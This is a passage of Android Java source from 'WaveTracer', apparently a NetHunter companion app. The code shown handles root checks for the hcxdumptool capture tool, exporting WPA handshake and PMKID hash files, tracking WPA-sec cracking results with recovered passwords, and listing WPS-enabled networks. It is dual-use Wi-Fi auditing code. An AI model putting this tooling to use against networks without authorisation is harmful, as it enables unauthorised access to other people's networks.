            Toast.makeText(this, "No se encontraron .22000 o .pcap para descargar.", Toast.LENGTH_LONG).show();
        } else {
            Toast.makeText(this, "Descargados " + copied + " archivo(s) en Downloads/WaveTracer.", Toast.LENGTH_LONG).show();
        }
    }

    private boolean copyToDownloads(File source) {
        InputStream input = null;
        OutputStream output = null;
        Uri uri = null;
        try {
            input = new FileInputStream(source);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                ContentValues values = new ContentValues();
                values.put(MediaStore.MediaColumns.DISPLAY_NAME, source.getName());
                values.put(MediaStore.MediaColumns.MIME_TYPE, "application/octet-stream");
                values.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS + "/" + DOWNLOAD_SUBDIR);
                values.put(MediaStore.MediaColumns.IS_PENDING, 1);
                uri = getContentResolver().insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values);
                if (uri == null) {
                    return false;
                }
                output = getContentResolver().openOutputStream(uri);
                if (output == null) {
                    return false;
                }
                copyStream(input, output);
                output.close();
                output = null;
                values.clear();
                values.put(MediaStore.MediaColumns.IS_PENDING, 0);
                getContentResolver().update(uri, values, null, null);
                return true;
            }

            File dir = new File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS), DOWNLOAD_SUBDIR);
            if (!dir.exists()) {
                dir.mkdirs();
            }
            File target = uniqueLocalFile(new File(dir, source.getName()));
            output = new FileOutputStream(target);
            copyStream(input, output);
            return true;
        } catch (IOException exception) {
            if (uri != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                getContentResolver().delete(uri, null, null);
            }
            return false;
        } finally {
            closeQuietly(input);
            closeQuietly(output);
        }
    }

    private File uniqueLocalFile(File file) {
        if (!file.exists()) {
            return file;
        }
        String name = file.getName();
        String stem = name;
        String ext = "";
        int dot = name.lastIndexOf('.');
        if (dot > 0) {
            stem = name.substring(0, dot);
            ext = name.substring(dot);
        }
        File parent = file.getParentFile();
        int index = 1;
        while (true) {
            File candidate = new File(parent, stem + "_" + index + ext);
            if (!candidate.exists()) {
                return candidate;
            }
            index++;
        }
    }

    private void copyStream(InputStream input, OutputStream output) throws IOException {
        byte[] buffer = new byte[16384];
        int read;
        while ((read = input.read(buffer)) != -1) {
            output.write(buffer, 0, read);
        }
        output.flush();
    }

    private void closeQuietly(java.io.Closeable closeable) {
        if (closeable == null) {
            return;
        }
        try {
            closeable.close();
        } catch (IOException ignored) {
        }
    }

    private File getExportsMirrorDir() {
        File shared = getSharedWaveTracerDir();
        return shared == null ? null : new File(shared, "exports");
    }

    private File getStateMirrorDir() {
        File shared = getSharedWaveTracerDir();
        File state = shared == null ? null : new File(shared, "state");
        if (state != null && !state.exists()) {
            state.mkdirs();
        }
        return state;
    }

    private Map<String, String> readSimpleProperties(File file) {
        Map<String, String> values = new LinkedHashMap<String, String>();
        if (file == null || !file.exists()) {
            return values;
        }
        BufferedReader reader = null;
        try {
            reader = new BufferedReader(new FileReader(file));
            String line;
            while ((line = reader.readLine()) != null) {
                int equals = line.indexOf('=');
                if (equals <= 0) {
                    continue;
                }
                values.put(line.substring(0, equals).trim(), line.substring(equals + 1).trim());
            }
        } catch (IOException ignored) {
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
        }
        return values;
    }

    private boolean isLiveStateStale(File statusFile, long maxAgeMs) {
        return statusFile == null || !statusFile.exists() || System.currentTimeMillis() - statusFile.lastModified() > maxAgeMs;
    }

    private boolean isHcxdumptoolRunning() {
        return runSuCommand(new String[] {
                "su",
                "root",
                "-c",
                "pidof hcxdumptool >/dev/null 2>&1 || pgrep -f '[h]cxdumptool' >/dev/null 2>&1"
        }) == 0;
    }

    private String valueOrDefault(String value, String fallback) {
        return value == null || value.length() == 0 ? fallback : value;
    }

    private boolean isSafeInterfaceName(String value) {
        return value != null && value.matches("[A-Za-z0-9_.:-]{1,32}");
    }

    private String firstNonEmptyLine(String value) {
        if (value == null) {
            return "";
        }
        String[] lines = value.split("\\r?\\n");
        for (String line : lines) {
            String trimmed = line.trim();
            if (trimmed.length() > 0) {
                return trimmed;
            }
        }
        return "";
    }

    private int parsePositiveInt(String value, int fallback) {
        try {
            int parsed = Integer.parseInt(value == null ? "" : value.trim());
            return parsed > 0 ? parsed : fallback;
        } catch (Exception exception) {
            return fallback;
        }
    }

    private String[] parseCsvLine(String line) {
        List<String> values = new ArrayList<String>();
        StringBuilder current = new StringBuilder();
        boolean quoted = false;
        for (int i = 0; i < line.length(); i++) {
            char c = line.charAt(i);
            if (quoted) {
                if (c == '"') {
                    if (i + 1 < line.length() && line.charAt(i + 1) == '"') {
                        current.append('"');
                        i++;
                    } else {
                        quoted = false;
                    }
                } else {
                    current.append(c);
                }
            } else if (c == '"') {
                quoted = true;
            } else if (c == ',') {
                values.add(current.toString());
                current.setLength(0);
            } else {
                current.append(c);
            }
        }
        values.add(current.toString());
        return values.toArray(new String[values.size()]);
    }

    private String stripTags(String value) {
        return value == null ? "" : value.replaceAll("(?is)<[^>]*>", "");
    }

    private String htmlDecode(String value) {
        if (value == null) {
            return "";
        }
        String decoded = value
                .replace("&amp;", "&")
                .replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&quot;", "\"")
                .replace("&#039;", "'")
                .replace("&apos;", "'");
        Matcher matcher = Pattern.compile("&#(x?[0-9a-fA-F]+);").matcher(decoded);
        StringBuffer buffer = new StringBuffer();
        while (matcher.find()) {
            String token = matcher.group(1);
            try {
                int codePoint = token.startsWith("x") || token.startsWith("X")
                        ? Integer.parseInt(token.substring(1), 16)
                        : Integer.parseInt(token, 10);
                matcher.appendReplacement(buffer, Matcher.quoteReplacement(new String(Character.toChars(codePoint))));
            } catch (Exception ignored) {
                matcher.appendReplacement(buffer, Matcher.quoteReplacement(matcher.group(0)));
            }
        }
        matcher.appendTail(buffer);
        return buffer.toString();
    }

    private String normalizeBssid(String value) {
        return value == null ? "" : value.replace(":", "").replace("-", "").replaceAll("[^A-Fa-f0-9]", "").toLowerCase(Locale.US);
    }

    private String lookupOuiVendor(String bssid) {
        Map<String, String> vendors = getOuiVendors();
        String key = normalizeBssid(bssid).toUpperCase(Locale.US);
        if (key.length() < 6) {
            return "NA";
        }
        String exact = vendors.get(key.substring(0, 6));
        if (exact != null && exact.length() > 0) {
            return exact;
        }
        String universal = universalOuiKey(key);
        String mapped = vendors.get(universal);
        return mapped == null || mapped.length() == 0 ? "OUI " + key.substring(0, 6) : mapped;
    }

    private String universalOuiKey(String macHex) {
        if (macHex == null || macHex.length() < 6) {
            return "";
        }
        try {
            int first = Integer.parseInt(macHex.substring(0, 2), 16);
            first = first & ~0x02;
            return String.format(Locale.US, "%02X%s", first, macHex.substring(2, 6));
        } catch (Exception exception) {
            return macHex.substring(0, 6);
        }
    }

    private Map<String, String> getOuiVendors() {
        if (ouiVendors != null) {
            return ouiVendors;
        }
        Map<String, String> vendors = new LinkedHashMap<String, String>();
        BufferedReader reader = null;
        try {
            reader = new BufferedReader(new InputStreamReader(getAssets().open("oui.csv"), StandardCharsets.UTF_8));
            String line;
            boolean first = true;
            Map<String, Integer> indexes = new LinkedHashMap<String, Integer>();
            while ((line = reader.readLine()) != null) {
                if (first) {
                    first = false;
                    String[] header = parseCsvLine(line);
                    for (int i = 0; i < header.length; i++) {
                        indexes.put(header[i].trim().toLowerCase(Locale.US), Integer.valueOf(i));
                    }
                    continue;
                }
                String[] values = parseCsvLine(line);
                String assignment = csvValue(values, indexes, "assignment", 1).replaceAll("[^A-Fa-f0-9]", "").toUpperCase(Locale.US);
                String vendor = csvValue(values, indexes, "organization name", 2).trim();
                if (assignment.length() >= 6 && vendor.length() > 0) {
                    vendors.put(assignment.substring(0, 6), vendor);
                }
            }
        } catch (IOException ignored) {
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
        }
        ouiVendors = vendors;
        return vendors;
    }

    private void launchInChroot(String command, boolean foreground) {
        Intent intent = new Intent(ACTION_EXECUTE);
        intent.setComponent(new ComponentName(NHTERM_PACKAGE, NHTERM_REMOTE_INTERFACE));
        intent.putExtra(EXTRA_EXECUTABLE, KALI_WRAPPER);
        intent.putExtra(EXTRA_COMMAND, command);
        intent.putExtra(EXTRA_SESSION_ID, "new");
        intent.putExtra(EXTRA_FOREGROUND, foreground);

        try {
            startActivity(intent);
        } catch (ActivityNotFoundException exception) {
            Toast.makeText(this, "NetHunter Terminal no esta instalado.", Toast.LENGTH_LONG).show();
        } catch (SecurityException exception) {
            Toast.makeText(this, "NetHunter Terminal bloqueo el Intent.", Toast.LENGTH_LONG).show();
        }
    }

    private void enableImmersiveMode() {
        View decorView = getWindow().getDecorView();
        decorView.setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                        | View.SYSTEM_UI_FLAG_FULLSCREEN
                        | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                        | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_LAYOUT_STABLE);
    }

    private View createDisclaimerOverlay() {
        FrameLayout overlay = new FrameLayout(this);
        overlay.setBackgroundColor(Color.argb(238, 15, 20, 28));

        LinearLayout panel = new LinearLayout(this);
        panel.setOrientation(LinearLayout.VERTICAL);
        panel.setPadding(dp(22), dp(22), dp(22), dp(22));
        panel.setBackgroundColor(Color.rgb(247, 248, 250));

        TextView title = title("Uso autorizado");
        panel.addView(title, fullWidth(12));

        TextView message = body("WaveTracer debe usarse unicamente con redes o entornos completamente controlados. El autor no se hace responsable de las consecuencias de un mal uso.");
        message.setTextSize(16);
        panel.addView(message, fullWidth(18));

        Button accept = primaryButton("Entiendo");
        accept.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                getSharedPreferences(PREFS, MODE_PRIVATE)
                        .edit()
                        .putBoolean(DISCLAIMER_ACCEPTED, true)
                        .apply();
                applyDisclaimerVisibility();
            }
        });
        panel.addView(accept, fullWidth(0));

        FrameLayout.LayoutParams panelParams = new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.WRAP_CONTENT);
        panelParams.gravity = Gravity.CENTER;
        int margin = dp(24);
        panelParams.setMargins(margin, margin, margin, margin);
        overlay.addView(panel, panelParams);
        return overlay;
    }

    private void applyDisclaimerVisibility() {
        SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
        boolean accepted = prefs.getBoolean(DISCLAIMER_ACCEPTED, false);
        if (disclaimerOverlay != null) {
            disclaimerOverlay.setVisibility(accepted ? View.GONE : View.VISIBLE);
        }
    }

    private String validationError(boolean showErrors, String message) {
        if (showErrors) {
            Toast.makeText(this, message, Toast.LENGTH_LONG).show();
        }
        return null;
    }

    private File getSharedWaveTracerDir() {
        File dir = getExternalFilesDir("wavetracer");
        if (dir != null && !dir.exists()) {
            dir.mkdirs();
        }
        return dir;
    }

    private String getAppMirrorChrootPath() {
        File sharedDir = getSharedWaveTracerDir();
        if (sharedDir == null) {
            return "";
        }
        return toChrootSdcardPath(sharedDir.getAbsolutePath());
    }

    private String toChrootSdcardPath(String androidPath) {
        if (androidPath.startsWith("/storage/emulated/0/")) {
            return "/sdcard/" + androidPath.substring("/storage/emulated/0/".length());
        }
        if (androidPath.equals("/storage/emulated/0")) {
            return "/sdcard";
        }
        return androidPath;
    }

    private String getVersionName() {
        try {
            PackageInfo info = getPackageManager().getPackageInfo(getPackageName(), 0);
            return info.versionName == null ? "unknown" : info.versionName;
        } catch (Exception exception) {
            return "unknown";
        }
    }

    private String safeName(String value) {
        String cleaned = value == null ? "" : value.replaceAll("[^A-Za-z0-9_.-]+", "_");
        while (cleaned.startsWith("_")) {
            cleaned = cleaned.substring(1);
        }
        while (cleaned.endsWith("_")) {
            cleaned = cleaned.substring(0, cleaned.length() - 1);
        }
        if (cleaned.length() == 0) {
            cleaned = "hidden_network";
        }
        if ("ALL".equalsIgnoreCase(cleaned)) {
            cleaned = "ALL_network";
        }
        return cleaned.length() > 80 ? cleaned.substring(0, 80) : cleaned;
    }

    private static class CaptureRecord {
        final String essid;
        final String type;
        final String bssid;
        final String lat;
        final String lon;
        final String capturedAt;

        CaptureRecord(String essid, String type, String bssid, String lat, String lon, String capturedAt) {
            this.essid = essid;
            this.type = type;
            this.bssid = bssid == null ? "" : bssid.replace(":", "").replace("-", "").toLowerCase(Locale.US);
            this.lat = lat == null || lat.length() == 0 ? "NA" : lat;
            this.lon = lon == null || lon.length() == 0 ? "NA" : lon;
            this.capturedAt = capturedAt == null || capturedAt.length() == 0 ? "NA" : capturedAt;
        }
    }

    private static class CaptureSummary {
        final Map<String, CaptureRecord> records = new LinkedHashMap<String, CaptureRecord>();
        String statusLine = "No hay hashes sincronizados aun.";
    }

    private static class WpaSecRecord {
        final String bssid;
        final String essid;
        String status;
        String password;

        WpaSecRecord(String bssid, String essid, String status, String password) {
            this.bssid = bssid;
            this.essid = essid;
            this.status = status;
            this.password = password == null ? "" : password;
        }
    }

    private static class WpaSecState {
        final Map<String, WpaSecRecord> records = new LinkedHashMap<String, WpaSecRecord>();
        int localCount = 0;
        String statusLine = "WPA-sec sin refrescar.";
    }

    private static class LiveNetworkRecord {
        final String bssid;
        final String essid;
        final String channel;
        final String lastSeen;
        final boolean handshake;
        final boolean pmkid;
        final String flags;

        LiveNetworkRecord(String bssid, String essid, String channel, String lastSeen, boolean handshake, boolean pmkid, String flags) {
            this.bssid = bssid == null ? "" : bssid.replace(":", "").replace("-", "").toLowerCase(Locale.US);
            this.essid = essid == null ? "" : essid;
            this.channel = channel == null ? "" : channel;
            this.lastSeen = lastSeen == null ? "" : lastSeen;
            this.handshake = handshake;
            this.pmkid = pmkid;
            this.flags = flags == null ? "" : flags;
        }

        String displayName() {
            return essid.length() == 0 ? "hidden_" + bssid : essid;
        }
    }

    private static class WpsNetworkRecord {
        final String essid;
        final String bssid;
        final String signal;
        final String channel;
        final String wpsVersion;
        final String manufacturer;
        final String seenAt;

        WpsNetworkRecord(String essid, String bssid, String signal, String channel, String wpsVersion, String manufacturer, String seenAt) {
            this.essid = essid == null ? "" : essid;
            this.bssid = bssid == null ? "" : bssid;
            this.signal = signal == null || signal.length() == 0 ? "NA" : signal;
            this.channel = channel == null || channel.length() == 0 ? "NA" : channel;
            this.wpsVersion = wpsVersion == null ? "" : wpsVersion;
            this.manufacturer = manufacturer == null ? "" : manufacturer;
            this.seenAt = seenAt == null ? "" : seenAt;
        }

        String displayName() {
            return essid.length() == 0 ? "hidden_" + bssid : essid;
        }

        boolean hasWps() {
            return wpsVersion.length() > 0;
        }

        boolean isWpsV1() {
            return wpsVersion.startsWith("1");
        }

        float signalValue() {
            try {
                return Float.parseFloat(signal);
            } catch (Exception exception) {
                return -120f;
            }
        }

        String signalText() {
            return "NA".equalsIgnoreCase(signal) ? "NA" : signal + " dBm";
        }
    }

    private static class MutableWpsRecord {
        String essid = "";
        String bssid = "";
        String signal = "NA";
        String channel = "";
        String freq = "";
        String wpsVersion = "";
        String wpsVersion2 = "";
        String manufacturer = "";
        String model = "";
        boolean hasWps = false;

        WpsNetworkRecord toRecord(String seenAt, String ouiVendor) {
            String displayVersion = wpsVersion2.length() > 0 ? wpsVersion2 : wpsVersion;
            String vendor = manufacturer.length() > 0 ? manufacturer : ouiVendor;
            if (model.length() > 0 && vendor.length() > 0 && vendor.indexOf(model) < 0) {
                vendor = vendor + " - " + model;
            }
            if (!hasWps && displayVersion.length() == 0) {
                displayVersion = "";
            }
            return new WpsNetworkRecord(
                    essid,
                    bssid,
                    signal,
                    channel.length() == 0 ? "NA" : channel,
                    displayVersion,
                    vendor,
                    seenAt);
        }
    }

    private static class LiveCaptureState {
        boolean running = false;
        String session = "";
        String updated = "";
        final Map<String, LiveNetworkRecord> networks = new LinkedHashMap<String, LiveNetworkRecord>();
    }

    private static class HttpResult {
        final int code;
        final String body;

        HttpResult(int code, String body) {
            this.code = code;
            this.body = body == null ? "" : body;
        }
    }

    private static class CommandResult {
        final int exitCode;
        final String output;

        CommandResult(int exitCode, String output) {
            this.exitCode = exitCode;
            this.output = output == null ? "" : output;
        }
    }

    private static class StreamResult {
        final int exitCode;

        StreamResult(int exitCode) {
            this.exitCode = exitCode;
        }
    }

    private static class StatusDotView extends View {
        private final Paint paint = new Paint(Paint.ANTI_ALIAS_FLAG);
        private boolean running = false;

        StatusDotView(Context context) {
            super(context);
        }

        void setRunning(boolean running) {
            if (this.running != running) {
                this.running = running;
                invalidate();
            }
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            paint.reset();
            paint.setAntiAlias(true);
            paint.setStyle(Paint.Style.FILL);
            paint.setColor(running ? Color.rgb(24, 164, 92) : Color.rgb(154, 162, 174));
            float radius = Math.min(getWidth(), getHeight()) / 2f;
            canvas.drawCircle(getWidth() / 2f, getHeight() / 2f, radius, paint);
        }
    }

    private static class HamburgerButton extends View {
        private final Paint paint = new Paint(Paint.ANTI_ALIAS_FLAG);

        HamburgerButton(Context context) {
            super(context);
            setClickable(true);
            setFocusable(true);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            float left = getWidth() * 0.30f;
            float right = getWidth() * 0.70f;
            float centerY = getHeight() / 2f;
            paint.reset();
            paint.setAntiAlias(true);
            paint.setColor(Color.rgb(28, 36, 50));
            paint.setStrokeWidth(Math.max(3f, getWidth() * 0.055f));
            paint.setStrokeCap(Paint.Cap.ROUND);
            canvas.drawLine(left, centerY - getHeight() * 0.18f, right, centerY - getHeight() * 0.18f, paint);
            canvas.drawLine(left, centerY, right, centerY, paint);
            canvas.drawLine(left, centerY + getHeight() * 0.18f, right, centerY + getHeight() * 0.18f, paint);
        }
    }

    private static class WifiSignalIcon extends View {
        private final Paint paint = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final float signal;

        WifiSignalIcon(Context context, float signal) {
            super(context);
            this.signal = signal;
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            paint.reset();
            paint.setAntiAlias(true);
            paint.setStyle(Paint.Style.FILL);
            int filled;
            int color;
            if (signal >= -60f) {
                filled = 4;
                color = Color.rgb(24, 164, 92);
            } else if (signal >= -75f) {
                filled = 3;
                color = Color.rgb(205, 142, 22);
            } else if (signal > -120f) {
                filled = 2;
                color = Color.rgb(190, 58, 58);
            } else {
                filled = 0;
                color = Color.rgb(154, 162, 174);
            }
            float width = getWidth();
            float height = getHeight();
            float gap = width * 0.08f;
            float barWidth = (width - gap * 5f) / 4f;
            for (int i = 0; i < 4; i++) {
                float barHeight = height * (0.28f + i * 0.18f);
                float left = gap + i * (barWidth + gap);
                float top = height - barHeight;
                RectF rect = new RectF(left, top, left + barWidth, height);
                paint.setColor(i < filled ? color : Color.rgb(218, 225, 234));
                canvas.drawRoundRect(rect, barWidth * 0.45f, barWidth * 0.45f, paint);
            }
        }
    }

    private static class WpaSecStatusIcon extends View {
        private final boolean cracked;
        private final Paint paint = new Paint(Paint.ANTI_ALIAS_FLAG);

        WpaSecStatusIcon(Context context, boolean cracked) {
            super(context);
            this.cracked = cracked;
            setFocusable(cracked);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            float left = getPaddingLeft();
            float top = getPaddingTop();
            float right = getWidth() - getPaddingRight();
            float bottom = getHeight() - getPaddingBottom();
            float size = Math.min(right - left, bottom - top);
            if (size <= 0) {
                return;
            }
            float cx = (left + right) / 2f;
            float cy = (top + bottom) / 2f;
            paint.reset();
            paint.setAntiAlias(true);
            paint.setStrokeWidth(Math.max(2f, size * 0.09f));
            paint.setStrokeCap(Paint.Cap.ROUND);
            paint.setStrokeJoin(Paint.Join.ROUND);
            paint.setColor(cracked ? Color.rgb(19, 104, 72) : Color.rgb(31, 78, 151));
            if (cracked) {
                drawOpenLock(canvas, cx, cy, size);
            } else {
                drawPendingClock(canvas, cx, cy, size);
            }
        }

        private void drawOpenLock(Canvas canvas, float cx, float cy, float size) {
            paint.setStyle(Paint.Style.STROKE);
            float bodyTop = cy + size * 0.04f;
            RectF body = new RectF(
                    cx - size * 0.28f,
                    bodyTop,
                    cx + size * 0.28f,
                    bodyTop + size * 0.34f);
            canvas.drawRoundRect(body, size * 0.08f, size * 0.08f, paint);

            Path shackle = new Path();
            shackle.moveTo(cx - size * 0.18f, bodyTop);
            shackle.lineTo(cx - size * 0.18f, cy - size * 0.17f);
            shackle.cubicTo(
                    cx - size * 0.18f,
                    cy - size * 0.42f,
                    cx + size * 0.08f,
                    cy - size * 0.50f,
                    cx + size * 0.25f,
                    cy - size * 0.31f);
            shackle.lineTo(cx + size * 0.34f, cy - size * 0.22f);
            canvas.drawPath(shackle, paint);

            paint.setStyle(Paint.Style.FILL);
            canvas.drawCircle(cx, bodyTop + size * 0.14f, size * 0.045f, paint);
            RectF keyStem = new RectF(
                    cx - size * 0.025f,
                    bodyTop + size * 0.16f,
                    cx + size * 0.025f,
                    bodyTop + size * 0.27f);
            canvas.drawRoundRect(keyStem, size * 0.02f, size * 0.02f, paint);
        }

        private void drawPendingClock(Canvas canvas, float cx, float cy, float size) {
            paint.setStyle(Paint.Style.STROKE);
            float radius = size * 0.42f;
            RectF outer = new RectF(cx - radius, cy - radius, cx + radius, cy + radius);
            canvas.drawArc(outer, -48f, 298f, false, paint);

            float endAngle = (float) Math.toRadians(250f);
            float tipX = cx + radius * (float) Math.cos(endAngle);
            float tipY = cy + radius * (float) Math.sin(endAngle);
            drawArrowHead(canvas, tipX, tipY, 340f, size * 0.16f);

            float clockRadius = size * 0.20f;
            paint.setStrokeWidth(Math.max(1.6f, size * 0.06f));
            canvas.drawCircle(cx, cy, clockRadius, paint);
            canvas.drawLine(cx, cy, cx, cy - clockRadius * 0.70f, paint);
            canvas.drawLine(cx, cy, cx + clockRadius * 0.60f, cy + clockRadius * 0.34f, paint);
        }

        private void drawArrowHead(Canvas canvas, float tipX, float tipY, float angleDegrees, float length) {
            float angle = (float) Math.toRadians(angleDegrees);
            float left = angle + (float) Math.toRadians(150f);
            float right = angle - (float) Math.toRadians(150f);
            Path arrow = new Path();
            arrow.moveTo(tipX, tipY);
            arrow.lineTo(tipX + length * (float) Math.cos(left), tipY + length * (float) Math.sin(left));
            arrow.moveTo(tipX, tipY);
            arrow.lineTo(tipX + length * (float) Math.cos(right), tipY + length * (float) Math.sin(right));
            canvas.drawPath(arrow, paint);
        }
    }

    private String shellQuote(String value) {
        return "'" + value.replace("'", "'\"'\"'") + "'";
    }

    private String shellSafeEcho(String value) {
        return value.replace("'", "").replace("\"", "").replace(";", "").replace("&", "").replace("|", "");
    }

    private void commandLine(StringBuilder builder, String line) {
        builder.append(line).append('\n');
    }

    private String oneLineShell(String script) {
        StringBuilder builder = new StringBuilder();
        String[] lines = script.replace('\r', '\n').split("\n");
        for (String rawLine : lines) {
            String line = rawLine.trim();
            if (line.length() == 0) {
                continue;
            }
            if (builder.length() > 0) {
                builder.append("; ");
            }
            builder.append(line);
        }
        return builder.toString()
                .replaceAll("\\bthen;\\s*", "then ")
                .replaceAll("\\belse;\\s*", "else ")
                .replaceAll(";\\s*;", ";");
    }

    private String joinShellCommands(String... commands) {
        StringBuilder builder = new StringBuilder();
        for (String command : commands) {
            if (command == null || command.length() == 0) {
                continue;
            }
            if (builder.length() > 0) {
                builder.append("; ");
            }
            builder.append(command);
        }
        return builder.toString();
    }

    private String value(EditText input, String fallback) {
        if (input == null || input.getText() == null) {
            return fallback;
        }
        String value = input.getText().toString();
        return value.length() == 0 ? fallback : value;
    }

    private LinearLayout verticalRoot() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int padding = dp(18);
        root.setPadding(padding, padding, padding, padding);
        return root;
    }

    private TextView title(String text) {
        TextView view = new TextView(this);
        view.setText(text);
        view.setTextSize(24);
        view.setTextColor(Color.rgb(22, 28, 38));
        view.setGravity(Gravity.START);
        return view;
    }

    private TextView body(String text) {
        TextView view = new TextView(this);
        view.setText(text);
        view.setTextSize(14);
        view.setTextColor(Color.rgb(76, 84, 96));
        view.setLineSpacing(0, 1.08f);
        return view;
    }

    private TextView label(String text) {
        TextView view = new TextView(this);
        view.setText(text);
        view.setTextSize(12);
        view.setTextColor(Color.rgb(88, 97, 111));
        view.setGravity(Gravity.START);
        return view;
    }

    private TextView counterBox(String label, String value) {
        TextView view = new TextView(this);
        view.setText(label + "\n" + value);
        view.setTextSize(15);
        view.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        view.setTextColor(Color.rgb(22, 28, 38));
        view.setGravity(Gravity.CENTER);
        view.setPadding(dp(12), dp(10), dp(12), dp(10));
        view.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));
        return view;
    }

    private GradientDrawable roundedBackground(int fillColor, int strokeColor, int radiusDp) {
        GradientDrawable drawable = new GradientDrawable();
        drawable.setColor(fillColor);
        drawable.setCornerRadius(dp(radiusDp));
        drawable.setStroke(dp(1), strokeColor);
        return drawable;
    }

    private EditText input(String hint, String text) {
        EditText input = new EditText(this);
        input.setHint(hint);
        input.setText(text);
        input.setTextSize(15);
        input.setSingleLine(true);
        input.setPadding(dp(10), dp(8), dp(10), dp(8));
        return input;
    }

    private CheckBox checkbox(String text, boolean checked) {
        CheckBox checkBox = new CheckBox(this);
        checkBox.setText(text);
        checkBox.setTextSize(14);
        checkBox.setTextColor(Color.rgb(43, 50, 62));
        checkBox.setChecked(checked);
        return checkBox;
    }

    private Button primaryButton(String text) {
        Button button = new Button(this);
        button.setText(text);
        button.setAllCaps(false);
        button.setMinHeight(dp(48));
        return button;
    }

    private LinearLayout labeled(String label, View child) {
        LinearLayout wrapper = new LinearLayout(this);
        wrapper.setOrientation(LinearLayout.VERTICAL);
        wrapper.addView(label(label), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        wrapper.addView(child, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        return wrapper;
    }

    private LinearLayout.LayoutParams fullWidth(int bottomMargin) {
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        params.setMargins(0, 0, 0, bottomMargin);
        return params;
    }

    private LinearLayout.LayoutParams weight(int weight, int rightMargin) {
        LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                weight);
        params.setMargins(0, 0, rightMargin, 0);
        return params;
    }

    private int dp(int value) {
        return Math.round(value * getResources().getDisplayMetrics().density);
    }

    private void hideKeyboard() {
        InputMethodManager manager = (InputMethodManager) getSystemService(Context.INPUT_METHOD_SERVICE);
        if (manager != null && interfaceInput != null) {
            manager.hideSoftInputFromWindow(interfaceInput.getWindowToken(), 0);
        }
    }
}
